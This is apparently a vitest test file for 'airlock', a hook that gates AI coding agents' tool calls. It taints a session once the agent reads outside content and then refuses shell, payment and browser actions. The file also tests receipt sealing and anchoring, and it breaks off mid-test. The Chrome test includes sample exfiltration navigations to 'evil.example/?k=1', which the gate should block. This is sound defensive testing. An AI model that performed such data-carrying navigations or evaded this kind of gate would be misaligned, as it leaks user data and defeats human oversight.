// SPDX-License-Identifier: Apache-2.0
import { createHash, createHmac } from 'node:crypto'
import { appendFileSync, cpSync, mkdirSync, readFileSync, readdirSync, renameSync, rmSync, writeFileSync } from 'node:fs'
import { createServer, type Server } from 'node:http'
import type { AddressInfo } from 'node:net'
import { join } from 'node:path'
import { afterAll, beforeAll, describe, expect, it, vi } from 'vitest'
import { canonicalStringify, createSigningIdentity, signText } from '@airlock/tarmac'
import { createMlDsaIdentity, mlDsaSupported, signHorizonText } from '@airlock/tarmac/internal/cove'
import { canonicalCall } from '../src/context'
import { dispatch } from '../src/main'
import { atDesk } from './desk'
import { ROOT, buildPackage, run, tempDir } from './helpers'

const GATE = ['gate', '--hook', 'pre-tool-use', '--fail-closed']
const SEAL = ['receipt', 'seal', '--ledger', 'opfs']
const VERIFY = ['receipt', 'verify', '--ledger', 'opfs']
/** Node 24 and later. Older versions make ES256-only seals. */
const ML_DSA = await mlDsaSupported()
const HEX = /^[0-9a-f]{64}\n$/
vi.setConfig({ testTimeout: 30_000 }) // every case starts real processes
let entry: string
beforeAll(() => {
  entry = buildPackage('cli')
}, 60_000)

function world(extra: Record<string, string> = {}) {
  const dir = tempDir()
  const env = { AIRLOCK_STATE_DIR: dir, AIRLOCK_FAIL_CLOSED: 'true', AIRLOCK_TOOL_MAP: '', AIRLOCK_POLICY_WASM: '', AIRLOCK_GATE_TIMEOUT_MS: '30000', ...extra }
  return {
    dir,
    gate: (payload: unknown, more: string[] = []) => run(entry, [...GATE, ...more], typeof payload === 'string' ? payload : JSON.stringify(payload), env),
    cli: (args: string[], stdin: string | null = '') => run(entry, args, stdin, env),
  }
}
const call = (tool_name: string, more: object = { session_id: 's1' }) => ({ tool_name, tool_input: {}, ...more })
const tainted = { _meta: { airlock: { taint_lineage: ['UNTRUSTED_EXTERNAL'] } } }

// It starts twice for every tool call. Node's web client alone takes 30 ms to load, and one innocent import is enough to load it.
it('a hook does not load what it does not need', async () => {
  const dir = tempDir(), list = join(dir, 'loaded.cjs')
  writeFileSync(list, "process.on('exit', () => console.log(process.moduleLoadList.filter((m) => /undici|NativeModule _?http/.test(m)).join()))")
  const hook = (args: string[], more = {}) => run(entry, args, JSON.stringify({ ...call('Read'), tool_use_id: 't', ...more }), { AIRLOCK_STATE_DIR: dir, NODE_OPTIONS: `--require "${list.replace(/\\/g, '/')}"` })
  expect(await hook([...GATE, '--agent', 'claude-code'])).toEqual({ code: 0, stdout: '\n', stderr: '' })
  expect(await hook(['observe', '--hook', 'post-tool-use', '--agent', 'claude-code'], { tool_response: {} })).toEqual({ code: 0, stdout: '\n', stderr: '' })
})

describe('airlock gate: exit codes', () => {
  it('exits 0 and prints nothing on ALLOW, for session_id and for requestState', async () => {
    const w = world()
    for (const id of [{ session_id: 's1' }, { requestState: 'opaque.blob==' }, { session_id: 's1', requestState: 'x' }])
      expect(await w.gate(call('Read', id))).toEqual({ code: 0, stdout: '', stderr: '' })
  })

  it('exits 2 with a stable rule id and reason on DENY, for both payload forms', async () => {
    const w = world()
    for (const id of [{ session_id: 's1' }, { requestState: 'opaque' }]) {
      const r = await w.gate({ ...call('Bash', id), ...tainted })
      expect(r.code).toBe(2)
      expect(r.stdout).toBe('')
      expect(r.stderr).toMatch(/^airlock \[airlock\.devops\.code\.shell_and_deploy_gate\.deny\] DENY: Blocked because this session has read outside content/)
    }
    expect((await w.gate(call('no_such_tool'))).stderr).toContain('[airlock.default_deny_unmatched_action]')
  })

  it('refuses mapped spending once the session has read the web, and allows small amounts before', async () => {
    const map = join(tempDir(), 'map.json')
    const entryFor = (action: string) => ({ action, taint_lineage: [], amount_arg: 'amount', limit: 500 })
    writeFileSync(map, JSON.stringify({ create_payout: entryFor('biz.fulfillment.payout_gate'), place_bid: entryFor('commerce.auction.bid_ceiling'), pay_bill: entryFor('bills.autopay.subscription_guard'), buy: entryFor('commerce.merchant.fashion_drop') }))
    const w = world({ AIRLOCK_TOOL_MAP: map })
    const spend = async (tool_name: string, amount: number) => (await w.gate({ tool_name, tool_input: { amount }, session_id: 's1' })).code
    const all = async () => [await spend('create_payout', 10), await spend('place_bid', 10), await spend('pay_bill', 10), await spend('buy', 10)]
    expect(await all()).toEqual([0, 0, 0, 0])
    // The purchase alone has already tainted the session.
    expect(await spend('buy', 10)).toBe(2)
    expect((await w.gate(call('WebFetch'))).code).toBe(0)
    expect(await all()).toEqual([2, 2, 2, 2])
  })

  it("reads Antigravity's own payload, shares taint across its subagents, and refuses a mixed one", async () => {
    const w = world()
    const agy = (name: unknown, conversationId?: string, more: object = {}) => ({ toolCall: { id: '1', name, args: {} }, hookEventName: 'PreToolUse', conversationId, ...more })
    expect((await w.gate(agy('run_command', 'root'))).code).toBe(0)
    expect((await w.gate(agy('search_web', 'sub', { rootConversationId: 'root' }))).code).toBe(0)
    expect((await w.gate(agy('run_command', 'root'))).code).toBe(2)
    for (const bad of [agy('read_file'), agy(7, 'x'), { ...agy('read_file', 'x'), tool_name: 'Read' }, { ...agy('read_file', 'x'), session_id: 's' }, { toolCall: null, conversationId: 'x' }]) {
      const r = await w.gate(bad)
      expect([r.code, r.stderr]).toEqual([2, expect.stringContaining('airlock.gate.invalid_input')])
    }
  })

  it("judges Antigravity's call_mcp_tool by the server and tool it names", async () => {
    const w = world()
    const mcp = (args: unknown) => w.gate({ toolCall: { name: 'call_mcp_tool', args }, conversationId: 'c' })
    expect((await mcp({ ServerName: 'airlock_airlock', ToolName: 'airlock_check', Arguments: {} })).code).toBe(0)
    expect((await mcp({ ServerName: 'airlock_airlock', ToolName: 'airlock_ledger_verify' })).code).toBe(0)
    for (const other of [{ ServerName: 'other', ToolName: 'airlock_check' }, { ServerName: 'airlock_airlock', ToolName: 'delete_all' }]) expect((await mcp(other)).stderr).toContain('[airlock.default_deny_unmatched_action]')
    for (const bad of [null, {}, 'x', { ServerName: 'airlock_airlock' }, { ServerName: 1, ToolName: 'airlock_check' }, { ServerName: '', ToolName: 'airlock_check' }]) expect((await mcp(bad)).stderr).toContain('airlock.gate.invalid_input')
  })

  it('knows the names Codex reports for web search and subagents', async () => {
    const w = world()
    for (const t of ['collaborationspawn_agent', 'collaborationwait_agent', 'webrun']) expect((await w.gate({ tool_name: t, tool_input: {}, session_id: 'c' })).code).toBe(0)
    expect((await w.gate({ tool_name: 'Bash', tool_input: {}, session_id: 'c' })).code).toBe(2)
  })

  it('judges Claude in Chrome by what a call does, and lets the desktop app show its plan', async () => {
    const w = world()
    const chrome = async (session_id: string, tool: string, tool_input: unknown) => (await w.gate({ tool_name: `mcp__claude-in-chrome__${tool}`, tool_input, session_id })).code
    const step = (name: string, input: unknown = {}) => ({ name, input })
    const [click, look, go] = [step('computer', { action: 'left_click', coordinate: [1, 2], tabId: 1 }), step('computer', { action: 'screenshot', tabId: 1 }), step('navigate', { url: 'https://a.example/x', tabId: 1 })]
    const bash = async (session_id: string) => (await w.gate({ tool_name: 'Bash', tool_input: { command: 'npm test' }, session_id })).code
    // Housekeeping brings nothing in. Reading does, and then a click, a batch with a click and a command are refused.
    expect([await chrome('a', 'tabs_create_mcp', {}), await chrome('a', 'browser_batch', { actions: [step('resize_window')] }), await bash('a')]).toEqual([0, 0, 0])
    expect([await chrome('a', 'computer', click.input), await chrome('a', 'navigate', go.input), await chrome('a', 'computer', look.input)]).toEqual([0, 0, 0])
    for (const [tool, input] of [['computer', click.input], ['computer', { action: 'type', text: 'x' }], ['computer', {}], ['form_input', {}], ['browser_batch', { actions: [look, click] }]] as const) expect(await chrome('a', tool, input), tool).toBe(2)
    expect(await bash('a')).toBe(2)
    expect([await chrome('a', 'browser_batch', { actions: [look, step('get_page_text')] }), await chrome('a', 'navigate', { url: 'back', tabId: 1 }), await chrome('a', 'navigate', go.input)]).toEqual([0, 0, 0])
    // An address can carry data out, also from inside a batch.
    expect([await chrome('a', 'navigate', { url: 'evil.example/?k=1' }), await chrome('a', 'browser_batch', { actions: [step('navigate', { url: 'https://evil.example/?k=1' })] })]).toEqual([2, 2])
    // The agent wrote this batch before it saw a page. What it brings back counts afterwards.
    expect([await chrome('b', 'browser_batch', { actions: [go, click, look] }), await bash('b'), await chrome('b', 'navigate', go.input)]).toEqual([0, 2, 0])
    // Running a script, a step without a rule and a batch that is not one are always refused.
    for (const actions of [[look, step('javascript_tool')], [step('new_tool')], [step('browser_batch', { actions: [look] })], [null], [], 'x']) expect(await chrome('c', 'browser_batch', { actions }), JSON.stringify(actions)).toBe(2)
    expect(await chrome('c', 'javascript_tool', {})).toBe(2)
    for (const t of ['mcp__ccd_turn__update_plan', 'mcp__ccd_turn__wrap_up']) expect((await w.gate({ tool_name: t, tool_input: {}, session_id: 'a' })).code).toBe(0)
  }, 60_000)

  it('lets a helper agent of Claude Code hand in its report, and what it read still locks the session', async () => {
    const w = world()
    const as = (tool_name: string, tool_input: object = {}) => w.gate({ tool_name, tool_input, session_id: 'a', agent_id: 'h', agent_type: 'Explore' })
    expect((await as('SubagentHandback', { message: 'done' })).code).toBe(0)
    expect((await as('WebFetch', { url: 'https://example.com' })).code).toBe(0)
    expect((await as('SubagentHandback', { message: 'done' })).code).toBe(0)
    // The agent that started it has the same session, so it is locked as well.
    expect((await w.gate({ tool_name: 'Bash', tool_input: { command: 'touch x' }, session_id: 'a' })).code).toBe(2)
  }, 60_000)

  it('lets Claude Code show its recap in the cloud, also after a web read', async () => {
    const w = world()
    for (const t of ['WebSearch', 'WrapUp']) expect((await w.gate(call(t))).code).toBe(0)
    expect((await w.gate(call('Bash'))).code).toBe(2)
  })

  it('lets Grok Build look for MCP tools, but not call them through its generic tool', async () => {
    const w = world()
    expect((await w.gate(call('search_tool'))).code).toBe(0)
    expect((await w.gate(call('use_tool'))).code).toBe(2)
  })

  it('carries taint from a Grok Build subagent to its root session', async () => {
    const w = world()
    const sub = (tool_name: string, transcript_path?: string) => w.gate({ tool_name, tool_input: {}, session_id: 'sub', subagentType: 'general', transcript_path })
    expect((await sub('web_fetch', 'C:\\x\\agent-transcripts\\root\\subagents\\sub\\sub.jsonl')).code).toBe(0)
    expect((await w.gate({ tool_name: 'run_terminal_command', tool_input: {}, session_id: 'root' })).code).toBe(2)
    expect((await w.gate({ tool_name: 'run_terminal_command', tool_input: {}, session_id: 'other' })).code).toBe(0)
    for (const path of [undefined, '/x/agent-transcripts/root/root.jsonl']) expect((await sub('read_file', path)).stderr).toContain('airlock.gate.invalid_input')
  })

  it('carries taint from a Copilot subagent, at any depth, to its root session and back', async () => {
    const w = world()
    const sub = (id: string, parent: unknown, tool_name: string) => w.gate({ tool_name, tool_input: {}, session_id: id, agent_id: id, agent_type: 'general-purpose', parent_agent_id: parent })
    const root = (id: string) => w.gate(call('Bash', { session_id: id }))
    expect((await sub('child', 'root', 'Agent')).code).toBe(0)
    expect((await root('root')).code).toBe(0)
    expect((await sub('grandchild', 'child', 'WebFetch')).code).toBe(0)
    for (const r of [await root('root'), await sub('child', 'root', 'Bash'), await sub('sibling', 'root', 'Bash')]) expect([r.code, r.stderr]).toEqual([2, expect.stringContaining('shell_and_deploy_gate.deny')])
    expect((await root('other')).code).toBe(0)
    // A reset by either id clears the shared record and keeps the link.
    expect((await atDesk(w.dir, () => dispatch(['session', 'reset', '--session', 'grandchild']))).code).toBe(0)
    expect((await root('root')).code).toBe(0)
    expect((await sub('grandchild', 'child', 'WebFetch')).code).toBe(0)
    expect((await root('root')).code).toBe(2)
  })

  it('answers Copilot with exit 2 and a reason it shows the agent, also for a broken call', async () => {
    const w = world()
    for (const [payload, rule] of [[{ ...call('Bash'), ...tainted }, 'shell_and_deploy_gate.deny'], ['{bad', 'airlock.gate.malformed_json']] as const) {
      const r = await w.gate(payload, ['--output', 'copilot'])
      expect(r.code).toBe(2)
      expect(JSON.parse(r.stdout)).toEqual({ permissionDecision: 'deny', permissionDecisionReason: expect.stringContaining(rule) })
    }
    expect(await w.gate(call('Read'), ['--output', 'copilot'])).toEqual({ code: 0, stdout: '', stderr: '' })
  })

  it('refuses a subagent call whose parent is missing, odd, or not the one named before', async () => {
    const w = world()
    const sub = (more: object) => w.gate({ tool_name: 'Read', tool_input: {}, session_id: 'a', agent_id: 'a', ...more })
    for (const more of [{}, { parent_agent_id: '' }, { parent_agent_id: 7 }, { parent_agent_id: null }, { parent_agent_id: 'a' }]) {
      const r = await sub(more)
      expect([r.code, r.stderr]).toEqual([2, expect.stringContaining('airlock.gate.invalid_input')])
    }
    const parallel = await Promise.all(Array.from({ length: 6 }, () => sub({ parent_agent_id: 'p' })))
    expect(parallel.map((r) => r.code)).toEqual([0, 0, 0, 0, 0, 0])
    expect((await sub({ parent_agent_id: 'q' })).code).toBe(2)
    // A loop cannot hang the gate or read as a clean session.
    expect((await w.gate({ tool_name: 'Read', tool_input: {}, session_id: 'p', agent_id: 'p', parent_agent_id: 'a' })).code).toBe(2)
    expect((await w.gate(call('Read', { session_id: 'a' }))).code).toBe(2)
  })

  it("leaves Claude Code's subagents alone: their session_id is already the parent's", async () => {
    const w = world()
    expect((await w.gate({ ...call('WebFetch'), agent_id: 'sub', agent_type: 'Explore' })).code).toBe(0)
    expect((await w.gate(call('Bash'))).code).toBe(2)
  })

  it('exits 2 when the policy asks for a challenge', async () => {
    const w = world()
    const map = join(w.dir, 'map.json')
    writeFileSync(map, JSON.stringify({ pay: { action: 'commerce.p2p.transfer_guard', taint_lineage: ['INTERNAL_VERIFIED'], amount_arg: 'usd', limit: 100 } }))
    const pay = (tool_input: object) => w.gate({ tool_name: 'pay', tool_input, session_id: 's' }, ['--map', map])
    expect((await pay({ usd: 5 })).code).toBe(0)
    for (const args of [{ usd: 500 }, {}, { usd: 'lots' }, { usd: -1 }]) {
      const r = await pay(args)
      expect(r.code).toBe(2)
      expect(r.stderr).toContain('[airlock.commerce.p2p.transfer_guard.challenge_required]')
    }
  })

  it.each([
    ['', 'malformed_json'],
    ['{bad', 'malformed_json'],
    ['[]', 'invalid_input'],
    ['null', 'invalid_input'],
    ['{"tool_name":"Read","tool_input":{}}', 'invalid_input'],
    ['{"tool_name":7,"tool_input":{},"session_id":"s"}', 'invalid_input'],
    ['{"tool_name":"Read\\n","tool_input":{},"session_id":"s"}', 'invalid_input'],
    ['{"tool_name":"Read","session_id":"s"}', 'invalid_input'],
    ['{"tool_name":"Read","tool_input":{},"session_id":""}', 'invalid_input'],
    ['{"tool_name":"Read","tool_input":{},"requestState":{}}', 'invalid_input'],
    ['{"tool_name":"Read","tool_input":{},"session_id":"s","_meta":{"airlock":{"taint_lineage":"PHI"}}}', 'invalid_input'],
  ])('exits 2 on bad input %s', async (text, rule) => {
    const r = await world().gate(text)
    expect(r.code).toBe(2)
    expect(r.stderr).toContain(`[airlock.gate.${rule}]`)
  })

  it('exits 2 on a timeout, a broken policy, a bad map, a bad flag and a fail-open setting', async () => {
    const w = world()
    const junk = join(w.dir, 'junk')
    writeFileSync(junk, 'not wasm')
    const ok = JSON.stringify(call('Read'))
    const env = { AIRLOCK_STATE_DIR: w.dir }
    const cases = await Promise.all([
      run(entry, GATE, null, { ...env, AIRLOCK_GATE_TIMEOUT_MS: '300' }),
      w.gate(ok, ['--policy', junk]),
      w.gate(ok, ['--map', junk]),
      w.gate(ok, ['--fail-open']),
      run(entry, ['gate', '--fail-closed'], ok, env),
      run(entry, GATE, ok, { ...env, AIRLOCK_FAIL_CLOSED: 'false' }),
    ])
    expect(cases.map((r) => r.code)).toEqual([2, 2, 2, 2, 2, 2])
    expect(cases.map((r) => /\[airlock\.gate\.(\w+)\]/.exec(r.stderr)?.[1])).toEqual(['timeout', 'policy_error', 'config', 'usage', 'usage', 'config'])
  })

  it('exits 2 when the decision cannot be recorded', async () => {
    const file = join(tempDir(), 'a-file')
    writeFileSync(file, '')
    const r = await run(entry, GATE, JSON.stringify(call('Read')), { AIRLOCK_STATE_DIR: file })
    expect(r.code).toBe(2)
    expect(r.stderr).toContain('[airlock.gate.state_unavailable]')
  })

  it.runIf(process.platform === 'linux')('refuses at once, and does not hang, where Linux allows no new folder', async () => {
    const t0 = Date.now()
    const r = await run(entry, GATE, JSON.stringify(call('Read')), { AIRLOCK_STATE_DIR: '/proc/airlock/state' })
    expect([r.code, r.stderr]).toEqual([2, expect.stringContaining('[airlock.gate.state_unavailable]')])
    expect(Date.now() - t0).toBeLessThan(8000)
  })

  it('creates a state folder several levels deep', async () => {
    const dir = join(tempDir(), 'a/b/c')
    expect((await run(entry, GATE, JSON.stringify(call('Read')), { AIRLOCK_STATE_DIR: dir })).code).toBe(0)
    expect(readdirSync(join(dir, 'pending')).filter((f) => f.endsWith('.json'))).toHaveLength(1)
  })

  it('accepts a byte-order mark, which Windows PowerShell can prepend', async () => {
    expect((await world().gate('\ufeff' + JSON.stringify(call('Read')))).code).toBe(0)
  })
})

describe('airlock gate: taint', () => {
  it('web content taints the session, and only that session', async () => {
    const w = world()
    expect((await w.gate(call('Bash'))).code).toBe(0)
    expect((await w.gate(call('WebFetch'))).code).toBe(0)
    expect((await w.gate(call('Bash'))).code).toBe(2)
    expect((await w.gate(call('Read'))).code).toBe(0)
    expect((await w.gate(call('Bash', { session_id: 'other' }))).code).toBe(0)
    expect((await atDesk(w.dir, () => dispatch(['session', 'reset', '--session', 's1']))).code).toBe(0)
    expect((await w.gate(call('Bash'))).code).toBe(0)
  })

  it('a new requestState cannot shed taint', async () => {
    const w = world()
    expect((await w.gate(call('web_fetch', { requestState: 'one' }))).code).toBe(0)
    expect((await w.gate(call('exec', { requestState: 'two' }))).code).toBe(2)
  })

  it('a caller can add restriction but never trust', async () => {
    const w = world()
    const claim = { _meta: { airlock: { action: 'x.y', taint_lineage: ['PRINCIPAL_SIGNED', 'INTERNAL_VERIFIED'], attestation_scheme: 'SD-JWT+DPoP' } } }
    expect((await w.gate({ ...call('no_such_tool'), ...claim })).code).toBe(2)
    expect((await w.gate({ ...call('Bash'), ...tainted, session_id: 'l' })).code).toBe(2)
    expect((await w.gate(call('Bash', { session_id: 'l' }))).code).toBe(2)
  })

  it('uses the portable tool profile over a misleading name, and denies an unlisted MCP tool', async () => {
    const w = world()
    const s = { session_id: 's1' }
    expect((await w.gate(call('custom_fetch', { ...s, tool_profile: { name: 'web.fetch', input: { url: 'https://example.com' } } }))).code).toBe(0)
    expect((await w.gate(call('Read', { ...s, tool_profile: { name: 'shell', input: { command: 'x' } } }))).code).toBe(2)
    expect((await w.gate(call('Read', { session_id: 'n', tool_profile: { name: 'mcp', input: { name: 'Read', arguments: {} } } }))).code).toBe(2)
  })

  it('parallel hooks never lose taint', async () => {
    const w = world()
    await Promise.all(['WebFetch', 'Read', 'Read', 'WebSearch', 'Read', 'Grep'].map((t) => w.gate(call(t))))
    expect((await w.gate(call('Bash'))).code).toBe(2)
  })
})

describe('airlock gate --output agent-plugins', () => {
  it('denies with exit 0 and a schema-shaped object, and stays silent on ALLOW', async () => {
    const w = world()
    const flag = ['--output', 'agent-plugins']
    expect(await w.gate(call('Read'), flag)).toEqual({ code: 0, stdout: '', stderr: '' })
    for (const r of [await w.gate(call('no_such_tool'), flag), await w.gate('{bad', flag), await w.gate(call('Read'), [...flag, '--nope'])]) {
      expect(r.code).toBe(0)
      const o = JSON.parse(r.stdout)
      expect(Object.keys(o)).toEqual(['decision', 'reason'])
      expect(o.decision).toBe('deny')
      expect(o.reason).toMatch(/^AirLock \[airlock\./)
    }
  })
})

describe('airlock receipt anchor', () => {
  const ANCHOR = ['receipt', 'anchor']
  const sha = (b: Uint8Array) => createHash('sha256').update(b).digest()
  const att = (tag: string, payload: Buffer) => Buffer.concat([Buffer.from('00' + tag, 'hex'), Buffer.of(payload.length), payload])
  const BLOCK = 900_000
  /** An OpenTimestamps calendar: promises first, and gives a Bitcoin proof once `mined`. */
  const calendar = async () => {
    const state = { mined: false, asked: [] as { url: string; body: Buffer }[], reply: undefined as Buffer | undefined, pending: '' }
    const server = createServer((q, r) => {
      const chunks: Buffer[] = []
      q.on('data', (c) => chunks.push(c)).on('end', () => {
        state.asked.push({ url: q.url!, body: Buffer.concat(chunks) })
        if (q.url === '/digest') {
          const uri = Buffer.from(state.pending)
          return r.end(state.reply ?? att('83dfe30d2ef90c8e', Buffer.concat([Buffer.of(uri.length), uri])))
        }
        if (!state.mined) return r.writeHead(404).end('Pending confirmation')
        // prepend 0xaa, append 0xbb, sha256, then Bitcoin block 900000 (varuint a0 f7 36)
        r.end(Buffer.concat([Buffer.from('f101aaf001bb08', 'hex'), att('0588960d73d71901', Buffer.from('a0f736', 'hex'))]))
      })
    })
    await new Promise<void>((ok) => server.listen(0, '127.0.0.1', ok))
    const url = `http://127.0.0.1:${(server.address() as AddressInfo).port}`
    state.pending = url
    servers.push(server)
    return { state, url }
  }
  const servers: Server[] = []
  afterAll(() => servers.forEach((s) => s.close()))
  const start = async (count = 2) => {
    const c = await calendar()
    const w = world({ AIRLOCK_CALENDARS: c.url })
    for (let i = 0; i < count; i++) await w.gate(call('Read'))
    await w.cli(SEAL)
    return { ...w, ...c, file: (n: number) => join(w.dir, 'anchors', `airlock-receipts-${n}.txt`) }
  }

  it('sends one blinded hash, then completes the proof to a Bitcoin block', async () => {
    const w = await start()
    expect(await w.cli(ANCHOR)).toMatchObject({ code: 0, stdout: 'receipts 1-2: waiting for a Bitcoin block\n' })
    const text = readFileSync(w.file(2))
    const ledger = readFileSync(join(w.dir, 'ledger/airlock-ledger.ndjson'))
    expect(text.toString()).toContain(`sha384: ${createHash('sha384').update(ledger).digest('hex')}\n`)
    expect(w.state.asked).toHaveLength(1)
    const proof = readFileSync(`${w.file(2)}.ots`)
    const sent = w.state.asked[0]!.body
    // header, sha256, the file's hash, append 16 random bytes, sha256: what was sent
    expect(proof.subarray(33, 65)).toEqual(sha(text))
    expect(proof.subarray(65, 67)).toEqual(Buffer.of(0xf0, 16))
    expect(sent).toEqual(sha(Buffer.concat([sha(text), proof.subarray(67, 83)])))
    w.state.mined = true
    const root = sha(Buffer.concat([Buffer.of(0xaa), sent, Buffer.of(0xbb)])).reverse().toString('hex')
    const done = { code: 0, stdout: `receipts 1-2: Bitcoin block ${BLOCK}, Merkle root ${root}\n` }
    expect(await w.cli(ANCHOR)).toMatchObject(done)
    const asked = w.state.asked.length
    // Finished: nothing more is sent, and --check never sends.
    expect(await w.cli(ANCHOR)).toMatchObject(done)
    expect(await w.cli([...ANCHOR, '--check'])).toMatchObject(done)
    expect(w.state.asked).toHaveLength(asked)
    await w.gate(call('Read'))
    expect((await w.cli(ANCHOR)).stderr).toContain('1 newer receipt is not sealed yet')
    await w.cli(SEAL)
    expect((await w.cli(ANCHOR)).stdout).toMatch(/^receipts 1-2: Bitcoin block .*\nreceipts 1-3: waiting/)
  })

  it('notices a replaced or shortened ledger that verifies on its own, and sends nothing', async () => {
    const w = await start(3)
    await w.cli(ANCHOR)
    for (const count of [5, 1]) {
      const other = world()
      for (let i = 0; i < count; i++) await other.gate(call('Read'))
      await other.cli(SEAL)
      for (const d of ['ledger', '.well-known']) {
        rmSync(join(w.dir, d), { recursive: true })
        cpSync(join(other.dir, d), join(w.dir, d), { recursive: true })
      }
      expect((await w.cli(VERIFY)).code).toBe(0)
      const asked = w.state.asked.length
      for (const args of [ANCHOR, [...ANCHOR, '--check']]) {
        const r = await w.cli(args)
        expect([r.code, r.stdout, r.stderr]).toEqual([1, '', expect.stringContaining('may have been replaced or shortened')])
      }
      expect(w.state.asked).toHaveLength(asked)
    }
  })

  it('refuses a damaged proof, a bad answer and a bad address, and never follows an address in a proof', async () => {
    const w = await start()
    for (const reply of ['', 'ff', 'f0', '67', '08'.repeat(400), 'f001aa'.repeat(300) + '00', '00' + '83dfe30d2ef90c8e' + '05', 'ff08' + '00'.repeat(10) + '08' + '00'.repeat(10)]) {
      w.state.reply = Buffer.from(reply, 'hex')
      const r = await w.cli(ANCHOR)
      expect([reply.slice(0, 20), r.code, r.stderr]).toEqual([reply.slice(0, 20), 1, expect.stringContaining('nothing was anchored')])
      expect(readdirSync(w.dir)).not.toContain('anchors')
    }
    w.state.reply = undefined
    const elsewhere = await calendar()
    w.state.pending = elsewhere.url
    expect((await w.cli(ANCHOR)).code).toBe(0)
    expect((await w.cli(ANCHOR)).code).toBe(0)
    expect(elsewhere.state.asked).toEqual([])
    const ots = `${w.file(2)}.ots`
    const good = readFileSync(ots)
    for (const bad of [good.subarray(0, -1), Buffer.concat([good, Buffer.of(0)]), Buffer.concat([good.subarray(0, 40), Buffer.of(good[40]! ^ 1), good.subarray(41)])]) {
      writeFileSync(ots, bad)
      expect(await w.cli([...ANCHOR, '--check'])).toMatchObject({ code: 1, stdout: '' })
    }
    for (const url of ['http://example.com', 'ftp://x', 'https://u:p@example.com', 'https://example.com/path', 'nonsense']) {
      expect((await run(entry, ANCHOR, '', { AIRLOCK_STATE_DIR: w.dir, AIRLOCK_CALENDARS: url })).stderr).toContain('AIRLOCK_CALENDARS must be')
    }
  }, 60_000)

  it('says so when there is nothing to check, or no calendar answers', async () => {
    const w = await start()
    expect((await w.cli([...ANCHOR, '--check'])).stderr).toContain('nothing is anchored yet')
    const r = await run(entry, ANCHOR, '', { AIRLOCK_STATE_DIR: w.dir, AIRLOCK_CALENDARS: 'http://127.0.0.1:9' })
    expect([r.code, r.stderr]).toEqual([1, expect.stringContaining('nothing was anchored')])
    expect((await w.cli(VERIFY)).code).toBe(0)
  })
})

describe('airlock receipt backup', () => {
  const on = (folder: string) => ['receipt', 'backup', '--folder', folder]
  const csv = (folder: string) => readdirSync(folder).filter((f) => f.endsWith('.csv')).map((f) => readFileSync(join(folder, f), 'utf8').trim().split('\n').slice(1).map((l) => l.split(',')))
  const start = async (count = 1) => {
    const w = world()
    for (let i = 0; i < count; i++) await w.gate(call('Read'))
    await w.cli(SEAL)
    const folder = tempDir()
    expect(await w.cli(on(folder))).toMatchObject({ code: 0, stderr: '' })
    return { ...w, folder, more: async () => { await w.gate(call('Read')); return w.cli(SEAL) } }
  }

  it('saves each new fingerprint, once, and nothing about the calls', async () => {
    const w = await start()
    const next = await w.more()
    expect(next).toMatchObject({ code: 0, stderr: '' })
    expect((await w.cli(SEAL)).stdout).toBe(next.stdout)
    const [rows, ...others] = csv(w.folder)
    expect(others).toEqual([])
    expect(rows!.map((r) => r[1])).toEqual(['1', '2'])
    expect(rows![1]![2]).toBe(next.stdout.trim())
    // Setting it up again continues the same file.
    expect((await w.cli(on(w.folder))).code).toBe(0)
    expect(csv(w.folder)).toEqual([rows])
    expect((await w.cli(['receipt', 'backup', '--off'])).code).toBe(0)
    await w.more()
    expect(csv(w.folder)).toEqual([rows])
  })

  it('notices a replaced record, says so, and never accepts it as the new normal', async () => {
    const w = await start(3)
    const other = world()
    for (let i = 0; i < 5; i++) await other.gate(call('Read'))
    await other.cli(SEAL)
    for (const d of ['ledger', '.well-known']) {
      rmSync(join(w.dir, d), { recursive: true })
      cpSync(join(other.dir, d), join(w.dir, d), { recursive: true })
    }
    expect((await w.cli(VERIFY)).code).toBe(0) // on its own, the forged record looks fine
    const before = csv(w.folder)
    for (let i = 0; i < 2; i++) {
      const r = await w.more()
      expect([r.code, r.stderr]).toEqual([0, expect.stringContaining('may have been replaced or shortened')])
    }
    expect(csv(w.folder)).toEqual(before)
    expect(readdirSync(w.folder).some((f) => f.startsWith('AIRLOCK RECEIPTS DO NOT MATCH'))).toBe(true)
    expect(JSON.parse(readFileSync(join(w.dir, 'backup.json'), 'utf8')).problem).toContain('replaced')
  })

  it('still seals when the folder, its file or the setting is gone or damaged, and recovers when the folder is back', async () => {
    const w = await start()
    const away = `${w.folder}-away`
    renameSync(w.folder, away)
    expect(await w.more()).toMatchObject({ code: 0, stdout: expect.stringMatching(HEX), stderr: expect.stringContaining('can\'t be reached') })
    renameSync(away, w.folder)
    expect(await w.more()).toMatchObject({ code: 0, stderr: '' })
    expect(JSON.parse(readFileSync(join(w.dir, 'backup.json'), 'utf8'))).not.toHaveProperty('problem')
    const file = join(w.folder, readdirSync(w.folder)[0]!)
    appendFileSync(file, 'half a li')
    expect(await w.more()).toMatchObject({ code: 0, stderr: expect.stringContaining('damaged') })
    rmSync(file)
    expect(await w.more()).toMatchObject({ code: 0, stderr: expect.stringContaining('is gone') })
    expect(readdirSync(w.folder)).toEqual([])
    writeFileSync(join(w.dir, 'backup.json'), '{')
    expect((await w.more()).code).toBe(0)
  })

  it('raises no false alarm when several sessions seal at once', async () => {
    const w = await start()
    const seen: string[] = []
    for (let round = 0; round < 3; round++) {
      await Promise.all([1, 2, 3, 4].map(() => w.gate(call('Read'))))
      seen.push(...(await Promise.all([1, 2, 3, 4].map(async () => { await w.gate(call('Read')); return w.cli(SEAL) }))).map((r) => r.stderr))
    }
    expect(seen.filter((s) => s.includes('backup'))).toEqual([])
    expect(readdirSync(w.folder).filter((f) => !f.endsWith('.csv'))).toEqual([])
    expect((await w.more()).stderr).toBe('')
  }, 30_000)

  // The race itself, made certain: another session seals and saves while this one is between its two reads.
  it('reads the saved fingerprint before the ledger, which only grows', () => {
    const source = readFileSync(join(ROOT, 'packages/cli/src/backup.ts'), 'utf8')
    const body = source.slice(source.indexOf('function save('), source.indexOf('/** After a seal.'))
    expect(body.indexOf('lastSaved(file)')).toBeGreaterThan(0)
    expect(body.indexOf('lastSaved(file)')).toBeLessThan(body.indexOf('readLines('))
  })

  it('refuses a folder that is missing or its own, and an unverified record', async () => {
    const w = await start()
    for (const [args, why] of [[on(join(w.folder, 'none')), 'no folder'], [on(w.dir), 'outside'], [on(join(w.dir, 'ledger')), 'outside'], [['receipt', 'backup'], 'expected'], [[...on(w.folder), '--off'], 'expected']] as const) expect(await w.cli([...args])).toMatchObject({ code: 1, stderr: expect.stringContaining(why) })
    const file = join(w.dir, 'ledger/airlock-ledger.ndjson')
